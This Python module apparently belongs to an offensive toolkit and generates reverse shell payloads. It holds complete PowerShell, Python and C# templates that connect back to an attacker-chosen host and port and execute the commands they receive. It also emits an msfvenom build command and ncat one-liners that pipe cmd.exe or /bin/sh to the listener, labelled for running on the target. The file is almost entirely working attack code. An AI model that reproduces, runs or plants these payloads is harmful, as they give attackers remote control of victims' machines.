"""
Reverse Generator — Generate reverse shell payloads
"""

import os
import base64
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class ReverseConfig(StagerConfig):
    """Reverse shell configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 4444
    platform: str = "windows"
    use_ssl: bool = False


class ReverseGenerator:
    """
    Generate reverse shell payloads in multiple formats
    
    Supports:
    - PowerShell
    - Python
    - Netcat
    - Ncat
    - C#
    - Raw shellcode
    """
    
    def __init__(self, config: Optional[ReverseConfig] = None):
        self.config = config or ReverseConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[ReverseConfig] = None) -> Tuple[str, str]:
        """
        Generate a reverse shell payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        if self.config.format.value == "ps1":
            return self._generate_ps1()
        elif self.config.format.value == "py":
            return self._generate_python()
        elif self.config.format.value == "cs":
            return self._generate_csharp()
        elif self.config.format.value == "exe":
            return self._generate_exe()
        else:
            return self._generate_generic()
    
    def _generate_ps1(self) -> Tuple[str, str]:
        """Generate PowerShell reverse shell"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        code = f'''
$lhost = "{lhost}"
$lport = {lport}

$client = New-Object System.Net.Sockets.TCPClient($lhost, $lport)
$stream = $client.GetStream()
$writer = New-Object System.IO.StreamWriter($stream)
$reader = New-Object System.IO.StreamReader($stream)

$writer.WriteLine("[*] Connected to $lhost`:$lport")
$writer.Flush()

while($true) {{
    $writer.Write("PS> ")
    $writer.Flush()
    $data = $reader.ReadLine()
    if ($data -eq "exit") {{
        break
    }}
    $result = & $data 2>&1 | Out-String
    $writer.WriteLine($result)
    $writer.Flush()
}}

$client.Close()
'''
        return "reverse_shell.ps1", code
    
    def _generate_python(self) -> Tuple[str, str]:
        """Generate Python reverse shell"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        code = f'''
import socket
import subprocess
import os
import sys

LHOST = "{lhost}"
LPORT = {lport}

def main():
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((LHOST, LPORT))
        sock.send(b"[*] Connected\\r\\n")
        
        while True:
            data = sock.recv(4096)
            if not data:
                break
            cmd = data.decode().strip()
            if cmd.lower() == 'exit':
                break
            try:
                proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                stdout, stderr = proc.communicate()
                sock.send(stdout + stderr + b"\\r\\n")
            except Exception as e:
                sock.send(str(e).encode() + b"\\r\\n")
    except:
        pass
    finally:
        sock.close()

if __name__ == "__main__":
    main()
'''
        return "reverse_shell.py", code
    
    def _generate_csharp(self) -> Tuple[str, str]:
        """Generate C# reverse shell"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        code = f'''
using System;
using System.Net.Sockets;
using System.IO;
using System.Diagnostics;

class Program
{{
    static void Main()
    {{
        string lhost = "{lhost}";
        int lport = {lport};
        
        try
        {{
            TcpClient client = new TcpClient(lhost, lport);
            NetworkStream stream = client.GetStream();
            StreamWriter writer = new StreamWriter(stream);
            StreamReader reader = new StreamReader(stream);
            
            writer.WriteLine("[*] Connected");
            writer.Flush();
            
            while (true)
            {{
                writer.Write("PS> ");
                writer.Flush();
                string cmd = reader.ReadLine();
                if (cmd == "exit") break;
                
                ProcessStartInfo psi = new ProcessStartInfo();
                psi.FileName = "cmd.exe";
                psi.Arguments = "/c " + cmd;
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                
                Process proc = Process.Start(psi);
                string output = proc.StandardOutput.ReadToEnd();
                string error = proc.StandardError.ReadToEnd();
                writer.WriteLine(output + error);
                writer.Flush();
            }}
            
            client.Close();
        }}
        catch {{}}
    }}
}}
'''
        return "reverse_shell.cs", code
    
    def _generate_exe(self) -> Tuple[str, str]:
        """Generate executable reverse shell"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        return "reverse_shell.exe", f"# Executable placeholder - compile with: msfvenom -p windows/x64/shell_reverse_tcp LHOST={lhost} LPORT={lport} -f exe -o reverse_shell.exe"
    
    def _generate_generic(self) -> Tuple[str, str]:
        """Generate generic reverse shell"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        if self.config.platform == "windows":
            cmd = f'ncat -e cmd.exe {lhost} {lport}'
        else:
            cmd = f'ncat -e /bin/sh {lhost} {lport}'
        
        return f"reverse_shell_{lport}.txt", f"# Run this command on the target:\n{cmd}"
